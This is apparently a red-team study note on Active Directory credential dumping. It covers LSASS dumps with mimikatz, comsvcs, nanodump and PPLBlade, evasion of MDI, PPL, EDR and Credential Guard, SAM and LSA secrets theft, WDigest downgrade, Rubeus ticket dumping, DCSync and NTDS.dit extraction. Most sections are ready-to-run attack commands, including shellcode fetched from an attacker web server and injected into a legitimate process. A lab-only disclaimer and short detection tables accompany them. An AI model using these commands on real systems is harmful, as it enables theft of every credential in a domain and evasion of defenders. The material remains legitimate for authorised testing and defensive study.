# 🔑 Active Directory – Credential Dumping

> 📝 Notes on extracting credentials from machines and the domain: **LSASS** (including getting past MDI/PPL/Credential Guard), **SAM/LSA Secrets** without touching LSASS, **Service Tickets**, and **DCSync** / **NTDS.dit** from the DC. Every technique comes with an explanation, the tools (GitHub badge), and an **OPSEC** rating.
> 🔗 **The next step** (reusing what you extracted: Pass-the-Hash / OverPass-the-Hash / Pass-the-Ticket) is in the [AD-Lateral-Movement](AD-Lateral-Movement.md) note. The table of **credential types in AD** (Plaintext/NTLM/Kerberos Keys/Tickets/Certificates and how each one is used) is there too, in section 0.
> ⚠️ For use in labs and authorized tests only.
> 💡 Diagrams written in `mermaid`: in Notion, click the block and choose **Preview**.

## 🔑 OPSEC key

| Symbol | Meaning |
|---|---|
| 🟢 | Quiet: hard to detect |
| 🟡 | Medium: may get logged |
| 🔴 | Loud: easily detected (MDI / EDR / SIEM) |

---

# 1️⃣ LSASS: the treasure, and the most watched

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSafetyKatz-181717?logo=github)](https://github.com/GhostPack/SafetyKatz)
[![GitHub](https://img.shields.io/badge/GitHub-skelsec%2Fpypykatz-181717?logo=github)](https://github.com/skelsec/pypykatz)

📌 **The idea:** **LSA** handles authentication on the machine, and its service is **LSASS**. LSASS stores credentials in many forms (NT hash, AES keys, Kerberos tickets...) when a user:
- logs on locally or over **RDP**
- uses **RunAs**
- runs a **Windows service** or a **scheduled task / batch job**
- uses a remote administration tool

```text
mimikatz # privilege::debug
mimikatz # sekurlsa::ekeys              # Kerberos keys (AES256 / RC4) – the ones you need for OPtH
mimikatz # sekurlsa::logonpasswords     # NT hashes + clear text passwords if present (WDigest / services)

SafetyKatz.exe "sekurlsa::ekeys" "exit"            # takes a minidump of LSASS and runs mimikatz on it
pypykatz.exe lsa minidump lsass.dmp                # analyze a dump offline on your own machine
```

📌 **Explanation:**
- **SafetyKatz** takes a **minidump** of LSASS, then loads mimikatz in memory and reads it.
- ⚠️ **mimikatz does not support the LSASS structures in Server 2025 and Windows 11** and returns `ERROR kuhl_m_sekurlsa_acquireLSA ; Logon list`. The fix: take a **dump** and read it **offline** with **pypykatz** (it supports the new structures: MSV, WDigest, Kerberos, DPAPI).
- From Linux: `impacket-secretsdump` (SAM, LSA and NTDS remotely).

🕵️ **OPSEC:** 🔴 LSASS is the **most monitored process** on Windows. Any handle opened on it, or any dump, is an alert in every EDR. If you can get what you need elsewhere (2️⃣), do that instead.

### Dumping LSASS without mimikatz (comsvcs.dll – LOLBAS)

```powershell
tasklist /FI "IMAGENAME eq lsass.exe"       # get the PID of lsass
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <lsass PID> C:\Users\Public\lsass.dmp full
# then read the dump offline on your own machine
pypykatz.exe lsa minidump C:\Users\Public\lsass.dmp
```

📌 **Explanation:** `comsvcs.dll` is a native Windows file (LOLBAS) with a function called `MiniDump` that takes a full process dump → it dumps LSASS **without dropping mimikatz** on the machine, and you read it later with pypykatz. Alternative: `rundll32 C:\Dumpert\Outflank-Dumpert.dll,Dump` (if available).

🕵️ **OPSEC:** 🔴 It still opens a handle on LSASS → EDR sees it; and `rundll32` dumping LSASS is a well-known suspicious behavior.

### Dumping LSASS under protection (MDI / PPL / Credential Guard)

[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fnanodump-181717?logo=github)](https://github.com/fortra/nanodump)
[![GitHub](https://img.shields.io/badge/GitHub-tastypepperoni%2FPPLBlade-181717?logo=github)](https://github.com/tastypepperoni/PPLBlade)

📌 **The idea:** When there is **MDI** (detects mimikatz signatures), **PPL** (blocks opening a handle to LSASS even for SYSTEM), or **Credential Guard**, you separate the **dump** step from the **parse** step: dump with a tool whose signatures are not known, move the dump to your machine, and read it offline. That way mimikatz never touches the live LSASS.

| Scenario | Tool | The idea |
|---|---|---|
| **MDI** detects mimikatz | `minidumpdotnet` / `nanodump` | clean dump → read it offline with mimikatz/pypykatz |
| **PPL** enabled | **PPLBlade** / PPLwindow / WSASS | handles PPL protection and dumps LSASS |
| **EDR** watches for handle opens | **Mockingjay** (process injection) | runs the dumper inside a legitimate process (no new allocation) |

```powershell
# (a) MDI bypass: dump with a .NET tool that is not signatured as mimikatz → parse offline
FindLSASSPID.exe                                  # get the PID
minidumpdotnet.exe <lsass PID> dump.dmp          # clean dump
#  on your machine:  mimikatz "sekurlsa::minidump dump.dmp" "sekurlsa::logonPasswords" exit
#  or:        pypykatz lsa minidump dump.dmp

# (b) nanodump (obfuscates the signature → restore is required before reading)
#  on the target it produces nano.dmp  →  on your machine:
restore_signature.exe nano.dmp
pypykatz lsa minidump nano.dmp

# (c) PPLBlade – LSASS dump under PPL + obfuscation → deobfuscate offline
#  on the target:  PPLBlade.exe --mode dump --name lsass.exe   →  PPLBlade.dmp
#  on your machine:
python deobfuscate.py --dumpname US-MAILMGMT-lsass.dmp
pypykatz.exe lsa minidump US-MAILMGMT-lsass-decrypted.dmp

# (d) from Linux with netexec (credentials/hash → LSA)
nxc smb <target> -u <user> -p <password> --lsa
```

📌 **The golden rule:** **dump on the target, parse on your machine.** mimikatz never touches the live LSASS → you avoid the MDI/EDR signatures that look for mimikatz itself.

---

#### 🅐 ProcDump (signed by Microsoft – the simplest option when there is no PPL)

```powershell
procdump.exe -accepteula -ma lsass.exe lsass.dmp     # SysInternals (signed)
# on your machine:
pypykatz lsa minidump lsass.dmp
```

📌 `procdump` is **signed**, so it often passes AppLocker/WDAC. But it does **not get past PPL**, and MDI/EDR still notice the handle opened on LSASS. A good starting point when protections are basic.

#### 🅑 MDI Bypass: `minidumpdotnet` (clean dump, parse offline)

```powershell
# on the target:
FindLSASSPID.exe                       # → PID of lsass (for example 628)
minidumpdotnet.exe 628 dump.dmp        # minidump through a .NET reimplementation (not the known MiniDumpWriteDump signature)
# move dump.dmp to your machine, then:
mimikatz.exe
mimikatz # sekurlsa::minidump dump.dmp
mimikatz # sekurlsa::logonPasswords
```

📌 `minidumpdotnet` takes the dump with a .NET reimplementation → the API call does not have the shape MDI looks for. Parsing with mimikatz happens offline on your machine → MDI does not see it.

#### 🅒 Mockingjay + nanodump (process injection without a new allocation)

```powershell
# ───── on your machine (ATTACKER) ─────
# 1) convert nanodump to shellcode with donut (it will dump and write to nano.dmp)
donut.exe -f 1 -p " -sc -f --write nano.dmp" -i nanodump.x64.exe -o nano.bin
# 2) prepare the Mockingjay package (the EXE + the DLLs it needs) and put nano.bin on your web server
Compress-Archive -Path msvcp140.dll,vcruntime140.dll,vcruntime140_1.dll,mockingjay.exe,mscorlib.ni.dll -DestinationPath mockingjay.zip
#    (move mockingjay.zip to the target + put nano.bin on http://<attacker IP>/)

# ───── on the target (TARGET) ─────
tar -xf mockingjay.zip -C Mockingjay
cd Mockingjay
mockingjay.exe <attacker IP> "/nano.bin"      # fetches the shellcode and injects it → produces nano.dmp
#    move nano.dmp to your machine

# ───── on your machine (ATTACKER) ─────
restore_signature.exe nano.dmp                # nanodump obfuscates the MDMP magic → restore it
pypykatz lsa minidump nano.dmp
```

📌 **Explanation:**
- **Mockingjay** injects the shellcode into an **already existing RWX section** inside a legitimate DLL (`msvcp140.dll`) → **no `VirtualAlloc` and no protection change** → it gets past EDRs that watch for RWX allocation. That is why you ship the VC++ runtime DLLs with it.
- **nanodump** is what actually takes the dump (running as shellcode inside the injection), and it **obfuscates** the dump signature so it is not recognized if written to disk → **`restore_signature`** repairs it before reading.
- ⚠️ `donut ... -eh ...` (exit-hooking) was marked with 🛑: it causes problems in some environments; use the version without `-eh`.

#### 🅓 PPLBlade (getting past PPL / LSA Protection)

[![GitHub](https://img.shields.io/badge/GitHub-tastypepperoni%2FPPLBlade-181717?logo=github)](https://github.com/tastypepperoni/PPLBlade)

```powershell
# ───── on your machine (ATTACKER) ─────
# 1) convert PPLBlade to shellcode (with its command embedded: dump lsass)
PPLBlade\donut.exe -a 2 -f 1 -i PPLBlade.exe -b 1 -p "--mode dump --name lsass.exe"   # → loader.bin
#    (-a 2 = amd64, -b 1 = bypass level, the result is loader.bin)
# 2) move the loader to the target + put loader.bin on your web server
echo F | xcopy C:\AD\Tools\DonutShellcodeLoader.exe \\<target>\C$\Users\Public\DonutShellcodeLoader.exe

# ───── on the target (TARGET) ─────
C:\Users\Public\DonutShellcodeLoader.exe <attacker IP> 8080 loader.bin   # fetches loader.bin and runs it → PPLBlade.dmp

# ───── on your machine (ATTACKER) ─────
echo F | xcopy \\<target>\C$\Users\Public\PPLBlade.dmp C:\AD\Tools\PPLBlade\TARGET-lsass.dmp
python deobfuscate.py --dumpname TARGET-lsass.dmp                 # deobfuscate
pypykatz.exe lsa minidump TARGET-lsass-decrypted.dmp
```

📌 **Explanation:** **PPL (Protected Process Light / RunAsPPL)** stops any process, even SYSTEM, from opening a full handle to LSASS. **PPLBlade** deals with this (it uses a driver / technique to raise its level), takes the dump, **obfuscates it**, and can send it over the network instead of writing it to disk. Deobfuscate with `deobfuscate.py` before pypykatz. Alternatives: **PPLwindow** and **WSASS**.

### How is RunAsPPL actually bypassed? (the concepts behind PPLBlade and others)

📌 **The protection precedence rule:** every protected process (**PP** or **PPL**) has a **Signer level**, and the rule is:
1. A **Protected Process (PP)** is stronger than a **Protected Process Light (PPL)**.
2. A process with a **higher** Signer level can open a handle to a PPL process with a **lower** level.
3. The lower process **cannot** go the other way.
4. Even a high-level PPL **cannot** open a PP with full access.

⚠️ **Protection is not a replacement for ACLs:** being PPL does not grant a process magic privileges; the account must hold the underlying permission in the first place.

| Process | Type | Signer Level |
|---|---|---|
| `wininit.exe` | PPL | **WinTcb** (the highest) |
| `lsass.exe` | PPL | **Lsa** |
| `MsMpEng.exe` (Defender) | PPL | **Antimalware** (the lowest in this example) |

📌 **What this means in practice:** the order here is `WinTcb > Lsa > Antimalware`, so `wininit.exe` can reach LSASS and Defender, and `lsass.exe` can reach Defender only, but **Defender can reach neither LSASS nor wininit**. This is not a flaw in Defender or LSASS. It is a deliberate hierarchy that lets higher-trust components do their job.

**3 categories of RunAsPPL bypass** (defensive concepts for understanding the risk, not ready-made operating steps):

| Category | The idea | Example |
|---|---|---|
| **Kernel Driver** | Load a signed driver that can modify `EPROCESS` data inside the kernel and remove/change the protection value | `mimidrv.sys` (mimikatz) |
| **BYOVD** (Bring Your Own Vulnerable Driver) | Load an official, signed driver that contains a **vulnerability**, and exploit it to execute/modify inside the kernel | an old driver with a dangerous IOCTL that allows memory access |
| **Handle Duplication** | Find another process (such as a security tool) that already holds an open handle on LSASS, and copy it into your process with `DuplicateHandle` instead of opening a new handle | Not guaranteed: "works sometimes", fairly random |

```text
# mimikatz – the classic method (a kernel driver modifies EPROCESS)
mimikatz # !+                                            # loads mimidrv.sys (a signed driver)
mimikatz # !processprotect /process:lsass.exe /remove    # removes the protection flag from EPROCESS
mimikatz # sekurlsa::logonpasswords                       # LSASS is now unprotected
mimikatz # !processprotect /process:lsass.exe /PPL        # (attempt to) restore the protection
```

📌 **Explanation:**
- Loading the driver is itself a **very visible trace** (kernel driver load), riskier and louder than running mimikatz alone, and any EDR or Code Integrity logging catches it easily.
- ⚠️ When mimikatz "restores" the protection afterwards, it does **not necessarily return it to its original level** (`Lsa-Light`); it may leave it at `WinTcb` instead. That looks like stronger protection, but the process is now at a different level from its original design, which can cause side effects.
- **BYOVD:** a digital signature **does not mean the driver is safe**. It can be genuinely signed yet old or weak, with a dangerous IOCTL. Defensively: keep drivers updated, block known vulnerable drivers (Microsoft vulnerable driver blocklist), enable **HVCI / Memory Integrity**, use **WDAC**, and monitor kernel driver loads.
- **Handle Duplication:** it does not start with `OpenProcess` on LSASS directly. It copies a handle that another process (usually a security tool) already holds using `DuplicateHandle`, so it sidesteps monitoring that only focuses on `OpenProcess` calls against `lsass.exe`. Success depends on a suitable handle existing, its access rights, reaching the source process, and the details of the environment and Windows version.

🕵️ **OPSEC:** 🔴🔴 Loading any non-standard kernel driver is one of the clearest and most serious IOCs (Sysmon **Event 6** "Driver loaded", Code Integrity Event 3065/3066, EDR kernel-callback hooks).

> 💡 **Why is PPL itself called "userland protection"?** Not because the kernel plays no part; the kernel is what enforces the allow/deny decision. The point is that PPL protects processes from each other **inside the user-mode world**. If the attacker gets arbitrary execution **inside the kernel itself** (through any of the three categories above), they can do almost anything: modify process data, change the protection level, read memory directly, load other drivers, and cross most user-mode boundaries. That is why RunAsPPL alone is not enough. You need other layers protecting the **kernel** itself: **Secure Boot**, system and driver updates, **HVCI / Memory Integrity**, **WDAC**, blocking weak drivers, monitoring driver loads, **EDR**, **Credential Guard**, and reducing user privileges.

#### 🅔 From Linux (netexec)

```bash
nxc smb <target> -u <user> -p <password> --lsa      # or -H <hash>
nxc smb <subnet> -u <user> -p <password> --sam       # local SAM
```

🕵️ **OPSEC:** 🔴 All of these methods open a handle to LSASS at some point, so they can be caught; their advantage is specifically getting past **mimikatz signatures** and **PPL**. **Always read the dump offline**, and delete the `.dmp` from the target once you have moved it.

🛡️ **Detection:** Sysmon **Event 10** (ProcessAccess on lsass.exe with GrantedAccess such as `0x1010`/`0x1410`), MDI "Suspected DCSync/credential theft", and large `.dmp` files being created.

### Mimikatz quick command reference

| Command | What it gets |
|---|---|
| `privilege::debug` | Required first (SeDebugPrivilege) |
| `token::elevate` | Elevate to SYSTEM (for SAM / SECURITY) |
| `sekurlsa::logonpasswords` | NT hashes + clear text passwords (WDigest) |
| `sekurlsa::ekeys` | Kerberos keys (AES256 / RC4) → for OPtH |
| `sekurlsa::tickets` | Kerberos tickets in memory |
| `sekurlsa::tspkg` | Credentials of RDP / Terminal Services sessions |
| `sekurlsa::dpapi` | DPAPI master keys cached in memory |
| `sekurlsa::minidump C:\lsass.dmp` | Read a dump instead of live memory |
| `kerberos::list /dump` | List + dump Kerberos tickets |
| `kerberos::ptt file.kirbi` | Pass-the-Ticket |
| `lsadump::sam` / `lsadump::secrets` | Local hashes / LSA secrets |
| `lsadump::lsa /inject` | Inject into LSASS and dump the DC's credentials |
| `lsadump::dcsync /user:krbtgt` | DCSync (section 5️⃣) |
| `vault::list` | Windows Vault credentials |
| `ts::sessions` | Existing RDP / TS sessions |

📌 **Explanation:** The same commands work in **SafetyKatz** / **SharpKatz** (`SharpKatz.exe --Command ekeys`) and **Invoke-Mimikatz** (`Invoke-Mimikatz -Command '"sekurlsa::ekeys"'`). To run a locally loaded function on many machines: `Invoke-Command -ScriptBlock ${function:Invoke-Mimikatz} -ComputerName (Get-Content servers.txt)`.

---

# 2️⃣ Credentials without touching LSASS

| Location | What it holds | How |
|---|---|---|
| **SAM hive** (Registry) | Hashes of **local** users | `lsadump::sam` |
| **LSA Secrets** (`HKLM\SECURITY\Policy\Secrets`) | Clear text passwords of **service accounts**, **Domain Cached Credentials**, the machine account password | `lsadump::secrets` (needs SYSTEM) |
| **DPAPI** (Disk) | Credential Manager / Vault, certificates, Azure tokens, KeePass | The **Windows-Local-PrivEsc** note (DPAPI section) |
| **Browsers** | Passwords and cookies | The **Windows-Local-PrivEsc** note (Browser) |
| **Insecure storage** | shares, files, console history | `Get-Content (Get-PSReadlineOption).HistorySavePath` |
| **Social Engineering** | phishing, consent grant | — |

```text
SafetyKatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"
SafetyKatz.exe "privilege::debug" "token::elevate" "lsadump::sam" "exit"
```

📌 **Explanation:** `token::elevate` makes you **SYSTEM** (required for the SECURITY hive keys). If a domain account runs as a **service** on the machine, its password sits in LSA Secrets in **clear text**.

🕵️ **OPSEC:** 🟡 Quieter than LSASS, but reading the SECURITY/SAM hives is monitored too.

### Saving the hives + reading them offline (without any attack tool)

```powershell
# on the target (SYSTEM / admin) – ordinary signed reg commands
reg save HKLM\SAM     C:\Users\Public\sam.save
reg save HKLM\SYSTEM  C:\Users\Public\system.save
reg save HKLM\SECURITY C:\Users\Public\security.save
# move them to your machine and read them offline:
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

📌 **Explanation:** `reg save` is a native Windows tool → it copies the hives without touching LSASS or dropping mimikatz. `secretsdump LOCAL` extracts local user hashes + LSA secrets + Cached Domain Credentials offline. 🟡 Much quieter than dumping LSASS.

### Forcing cleartext (WDigest downgrade)

```powershell
# make every new logon leave its password in clear text in memory (needs admin + a later logon)
reg add "HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest" /v UseLogonCredential /t REG_DWORD /d 1 /f
```

📌 **Explanation:** Since Windows 8.1 / Server 2012 R2, Microsoft stopped storing the WDigest password in clear text. If you set `UseLogonCredential = 1` → the next time a user logs on, the password is stored in **clear text** in LSASS again → `sekurlsa::logonpasswords` will return it. 🔴 You have to wait for a logon, and you modify a sensitive registry value.

### Multi-source harvesters

```powershell
lazagne.exe all                      # passwords from browsers, Wi-Fi, RDP, mail, DBs...
Invoke-SessionGopher -Thorough       # saved creds for PuTTY / WinSCP / RDP / FileZilla
```

📌 **Explanation:** **LaZagne** collects credentials from dozens of sources on the machine in one go. **SessionGopher** specializes in saved remote access tools. Both are useful on jump boxes and admin machines.

---

# 3️⃣ Credential Guard 🛡️

📌 **The idea:** Available since Windows 10 / Server 2016. It protects **NTLM hashes**, **Kerberos TGTs** and domain credentials → an LSASS dump comes back **empty** for those.

✅ **But it does not protect:**
- **Service Tickets** (TGS) → you can dump and use them (4️⃣)
- **DPAPI-protected credentials**
- **LSA Secrets**
- **Browser credentials / cookies** ... and more

```powershell
# is Credential Guard running? (1 = Credential Guard listed in SecurityServicesRunning)
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning
# is it locked with a UEFI lock? (0x2 = without UEFI lock – the default)
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v LsaCfgFlags
```

📌 **Note from the course:** the default setup is **without a UEFI lock**, so an admin on the machine can turn it off from the registry and **reboot**. That is **very loud** (reboot + changing security settings) and rarely acceptable in a real engagement; it is better to use the things Credential Guard does not protect. The full disabling commands (`LsaCfgFlags`) are in the **Operational Tips** note, section 6.3.

📌 **Bypass without a reboot (tools):** some tools **patch LSASS in memory** to bring back caching of cleartext credentials without disabling Credential Guard or rebooting: [BypassCredGuard](https://github.com/wh0amitz/BypassCredGuard) and [NativeBypassCredGuard](https://github.com/ricardojoserf/NativeBypassCredGuard). They modify `WDigest`/`UseLogonCredential` in LSASS memory → after that, every new logon leaves readable credentials. 🔴 Patching LSASS is heavily monitored.

## Why does `Rubeus tgtdeleg` fail with Credential Guard?

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

📌 **The idea:** `tgtdeleg` gets a usable TGT for the current user **without admin and without a password**. But it depends on **Unconstrained Delegation**, and Credential Guard blocks that on the client side.

**How does it work?**
1. It asks Windows (through SSPI) to authenticate with delegation to a service on a machine that has Unconstrained Delegation. The default in the Rubeus code is `cifs` on the DC.
2. Windows gets a **forwarded TGT** and puts it, encrypted, inside the **AP-REQ**, as if it were going to the service.
3. Rubeus takes the AP-REQ locally and never sends it.
4. It gets the service ticket's session key from the cache, decrypts with it and pulls out the TGT.

**Credential Guard breaks it at step 2:**
- The TGT's session key is protected inside **LSAIso**, a process isolated by virtualization that not even SYSTEM can read.
- A forwarded TGT has to travel with its session key, so the key would leave the isolation. Microsoft documents that Credential Guard blocks Kerberos Unconstrained Delegation completely.
- The result: the AP-REQ comes out with no TGT inside, so Rubeus has nothing to extract.

**What stops and what still works?**

| Technique | With Credential Guard | Note |
|---|---|---|
| `tgtdeleg` | ❌ | And every command that relies on it: `diamond /tgtdeleg`, `kerberoast /usetgtdeleg` and `kerberoast /rc4opsec` |
| Dumping a TGT from LSASS | ❌ | The ticket may come out, but its session key is not usable |
| NT hashes of domain users from LSASS | ❌ | The exception: credentials the user typed for NTLM authentication are not protected |
| `asktgt` with a password or hash you have | ✅ | Rubeus talks to the KDC itself, so the session key comes back to it and never goes through LSAIso |
| Normal `kerberoast` | ✅ | It requests ordinary service tickets |
| Service tickets from the cache | ✅ | Not protected (4️⃣). Without admin you only see the tickets of your own session |
| SAM hashes | ✅ | Not protected, but you need admin |

**The alternative if you have the account's password or key:** you do not need `tgtdeleg` at all.

```powershell
Rubeus.exe asktgt /user:<USER> /password:<PASSWORD> /domain:<DOMAIN> /nowrap
Rubeus.exe asktgt /user:<USER> /aes256:<AES256_KEY> /domain:<DOMAIN> /nowrap
```

**Make sure this is really the reason:**

```powershell
# True = Credential Guard is running
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning -contains 1
```

📌 **Explanation:** `SecurityServicesRunning` can return more than one number, and **1** is Credential Guard. It is **on by default** from Windows 11 22H2 and Server 2025 on domain-joined machines (not DCs) when the hardware and license qualify.

**If it says False, `tgtdeleg` can still fail because:**
- The user is a member of **Protected Users**.
- The account has **"Account is sensitive and cannot be delegated"**.
- The target does not have Unconstrained Delegation. Try `/target:<SPN>` with a service that does.
- The shell has no TGT at all, such as WinRM with a Network logon. Check with `klist`.

🕵️ **OPSEC:** 🟢 `tgtdeleg` itself does not touch LSASS memory, and it requests tickets through Windows. 🟡 `asktgt` talks to the KDC on port 88 from a process other than `lsass.exe`, which is detectable. Use `/aes256` instead of RC4 if you have the key.

---

# 4️⃣ Service Tickets (even with Credential Guard)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

```powershell
Rubeus.exe triage                                              # all tickets on the machine: LUID, user, service, expiry
Rubeus.exe dump /luid:0x592f5 /nowrap                          # dump the tickets of a specific session
Rubeus.exe dump /luid:0x11e8f942 /service:LDAP /nowrap         # LDAP tickets only
Rubeus.exe asktgs /service:LDAP/eu-dc.eu.local/eu.local /luid:0x11151897 /nowrap   # request a new TGS with that session's TGT
Rubeus.exe ptt /ticket:<base64>                                # Pass-the-Ticket into your own session
```

📌 **Explanation:** `triage` → pick the **LUID** of the user you care about → `dump` → `ptt` on your side. `asktgs /luid:` uses the TGT in that session (without extracting it) to request a TGS for a service you want.

---

# 5️⃣ DCSync: credentials from the DC without executing on it

[![GitHub](https://img.shields.io/badge/GitHub-MichaelGrafnetter%2FDSInternals-181717?logo=github)](https://github.com/MichaelGrafnetter/DSInternals)

![DCSync – a replication request to the DC](../images/diag-dcsync.png)
*(1) DRSUAPI bind → (2) `DsGetNCChanges` for one account (krbtgt) or all of them → (3) the DC checks the `Get-Changes` + `Get-Changes-All` rights → (4) NT hash and AES keys → Golden Ticket / PtH / OPtH. No code runs on the DC.*

```powershell
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"

Import-Module C:\AD\Tools\DSInternals.psd1
Get-ADReplAccount -SamAccountName administrator -Server us-dc
```

📌 **Explanation:** You pretend to be a **DC** and request replication of a given account's data (the **MS-DRSR** protocol) → it returns the hashes and keys **without any code execution on the DC**. By default you need **Domain Admins**, **Enterprise Admins** or **Domain Controllers** (or anyone with Replication rights, see the Persistence note).

🕵️ **OPSEC:** 🔴 MDI detects DCSync coming from an account or IP that is **not a DC**.

## The DCSync alternative: extracting NTDS.dit from the DC itself

📌 **The idea:** If you are admin **on the DC** itself, you can copy the whole domain database (**`NTDS.dit`**) + the `SYSTEM` hive → extract **every hash** offline. An alternative when DCSync is monitored (no DRSUAPI traffic from an unusual machine).

```powershell
# (a) ntdsutil IFM – takes a clean snapshot of NTDS + SYSTEM into a folder
ntdsutil "ac i ntds" "ifm" "create full C:\Users\Public\ifm" q q

# (b) manual VSS – create a shadow copy and copy from it (NTDS is locked while running)
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\Windows\NTDS\NTDS.dit C:\Users\Public\ntds.dit
reg save HKLM\SYSTEM C:\Users\Public\system.save
vssadmin delete shadows /for=C: /quiet

# on your machine – extract every hash offline
impacket-secretsdump -ntds ntds.dit -system system.save LOCAL
```

📌 **Explanation:** `ntdsutil ... ifm` (Install-From-Media) is the cleanest method; Microsoft uses it itself. Then `secretsdump -ntds` extracts **every** domain user with their hashes (including `krbtgt` for the Golden Ticket). Directly from Linux: `nxc smb <dc> -u <DA> -p <pw> --ntds`.

🕵️ **OPSEC:** 🟡 Quieter than DCSync in terms of network signatures (no DRSUAPI from an unusual machine), but creating a shadow copy and running `ntdsutil` on a DC are logged (Event 325/327, 8222). You need to be admin on the DC in the first place.

---

# 🛡️ Detection and protection

| Technique | Detection | Protection |
|---|---|---|
| **LSASS dump** | Handle opened on LSASS (Sysmon 10), EDR | **RunAsPPL**, **Credential Guard**, an ASR rule for LSASS |
| **LSA Secrets / SAM** | Hive reads | **gMSA** instead of service accounts with passwords, LAPS for local admin |
| **Service Tickets** | Unusual 4769 events | Tiering: do not let tier-0 log on to lower machines |
| **DCSync** | MDI (replication from a non-DC), 4662 | Monitor Replication rights on the domain root |

> 💡 **The key principle (from the course):** the easiest detection for all of this = **access from a lower tier to a higher asset** (for example a DA logging on to an ordinary server, or a server account talking to the DC in an odd way). The real protection: **Tiering / Enterprise Access Model** + **Protected Users** + stopping admins from logging on to lower-tier machines.

---

# 📚 References

- [Microsoft – How Credential Guard works](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/how-it-works) · [Considerations and known issues](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/considerations-known-issues) · [Rubeus – tgtdeleg](https://github.com/GhostPack/Rubeus#tgtdeleg)
- [nanodump](https://github.com/fortra/nanodump) · [PPLBlade](https://github.com/tastypepperoni/PPLBlade) · [Unit42 – Bypassing PPL](https://unit42.paloaltonetworks.com/bypassing-windows-ppl-pplhost/): LSASS dump under protection
- [BypassCredGuard](https://github.com/wh0amitz/BypassCredGuard) · [NativeBypassCredGuard](https://github.com/ricardojoserf/NativeBypassCredGuard): getting past Credential Guard
- [HackBrowserData](https://github.com/moonD4rk/HackBrowserData): browser credentials

